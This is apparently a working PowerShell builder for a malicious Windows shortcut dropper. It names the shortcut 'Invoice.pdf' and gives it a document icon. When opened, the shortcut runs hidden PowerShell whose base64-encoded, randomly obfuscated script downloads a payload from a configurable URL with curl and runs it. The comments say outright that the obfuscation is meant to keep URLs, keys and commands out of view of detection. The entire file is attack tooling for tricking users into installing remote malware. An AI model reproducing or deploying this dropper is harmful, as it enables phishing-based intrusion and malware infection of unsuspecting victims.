# make_ps_lnk.ps1 - lnk dropper whose command line is an encoded, obfuscated
# PowerShell payload. The visible target line is powershell -enc <base64>
# only; the script inside is rebuilt from randomised fragments each build, so
# no stable plaintext URL/key/curl appears in the lnk or the process args.
#
#   powershell -File tools\make_ps_lnk.ps1 -PayloadUrl "http://host:10013/s" \
#       -Key "prase-key" -Name "Invoice.pdf" -OutDir C:\temp
param(
    [string]$PayloadUrl = "http://127.0.0.1:10013/s",
    [string]$Key = "prase-key",
    [string]$Name = "Invoice.pdf",
    [string]$OutDir = (Join-Path $env:USERPROFILE "Desktop"),
    [string]$PayloadName = "~rbh_stage1.exe",
    [string]$Icon = "%SystemRoot%\System32\imageres.dll,4",
    [string]$WorkDir = "$env:SystemRoot\System32"
)

$ErrorActionPreference = 'Stop'
$script:rng = [Random]::new([Guid]::NewGuid().GetHashCode())
function Rand([int]$n) { $script:rng.Next($n) }

# "expr that yields string" - either a reversed literal or a char-code join,
# picked at random so every generated lnk differs.
function Frag([string]$s) {
    if ((Rand 2) -eq 0) {
        $rev = -join ($s.ToCharArray()[($s.Length - 1)..0])
        return "'" + $rev + "'[" + ($s.Length - 1) + "..0] -join ''"
    }
    $codes = ($s.ToCharArray() | ForEach-Object { [int]$_ }) -join ','
    return "[char[]]@(" + $codes + ") -join ''"
}

# Split into 2-3 random pieces, each obfuscated differently.
function SplitExpr([string]$s) {
    if ($s.Length -lt 5) { return Frag $s }
    $cuts = @(2..($s.Length - 2) | Where-Object { $_ -gt 1 -and $_ -lt ($s.Length - 1) })
    if ($cuts.Count -eq 0) { return Frag $s }
    # Short strings get one fragment: each extra split costs ~15 chars and the
    # lnk argument field is the hard budget.
    $want = if ($s.Length -ge 30) { 1 + (Rand 2) } else { 1 }
    $chosen = @($cuts | Sort-Object { $script:rng.Next() } | Select-Object -First $want | Sort-Object)
    $parts = @()
    $start = 0
    foreach ($c in $chosen) { $parts += $s.Substring($start, $c - $start); $start = $c }
    $parts += $s.Substring($start)
    return ($parts | ForEach-Object { '(' + (Frag $_) + ')' }) -join '+'
}

function VarName([string]$prefix) {
    return $prefix + [char]((Rand 26) + 97)
}

$v1 = VarName 'a'; $v2 = VarName 'b'; $v3 = VarName 'c'; $v4 = VarName 'd'
$curlExpr = SplitExpr 'curl.exe'
$urlExpr  = SplitExpr $PayloadUrl
$keyExpr  = SplitExpr $Key
$outExpr  = SplitExpr ($PayloadName -replace '^~', '')

# The template is single-quoted: the dollar signs stay literal until the
# placeholders are replaced with the generated fragments.
# Arguments are capped at 1023 chars in a lnk, and the encoded command is
# ~2.7x the script length - so the script stays lean on purpose.
$template = @'
$__V1__ = __CURL__
$__V2__ = __URL__
$__V3__ = __KEY__
& $__V1__ -s -H ('X-RBH-Key:'+$__V3__) -o ($__V4__=$env:TEMP+'\'+__OUT__) $__V2__
saps $__V4__
'@
$script = $template.
    Replace('__V1__', $v1).Replace('__V2__', $v2).
    Replace('__V3__', $v3).Replace('__V4__', $v4).
    Replace('__CURL__', $curlExpr).Replace('__URL__', $urlExpr).
    Replace('__KEY__', $keyExpr).Replace('__OUT__', $outExpr)

# Sanity: every fragment must deobfuscate to the value that was asked for.
foreach ($pair in @(@($curlExpr, 'curl.exe'), @($urlExpr, $PayloadUrl), @($keyExpr, $Key))) {
    $got = Invoke-Expression $pair[0]
    if ($got -ne $pair[1]) { throw "fragment round-trip failed: $got != $($pair[1])" }
}

$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($script))
if ($b64.Length -gt 1000) { throw "encoded command too long for a lnk: $($b64.Length) chars (limit ~1023 with the prefix)" }

$lnkPath = Join-Path $OutDir ($Name + '.lnk')
$shell = New-Object -ComObject WScript.Shell
$shortcut = $shell.CreateShortcut($lnkPath)
$shortcut.TargetPath = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
$shortcut.Arguments = '-NoP -W Hidden -Enc ' + $b64
$shortcut.WorkingDirectory = $WorkDir
$shortcut.WindowStyle = 7
$shortcut.IconLocation = $Icon
$shortcut.Description = $Name
$shortcut.Save()

Write-Output ("[+] " + $lnkPath)
Write-Output ("    visible args: -NoP -W Hidden -Enc " + $b64.Substring(0, 24) + "... (" + $b64.Length + " chars)")
Write-Output ("    inner script:")
$script -split [Environment]::NewLine | ForEach-Object { Write-Output ('      ' + $_) }
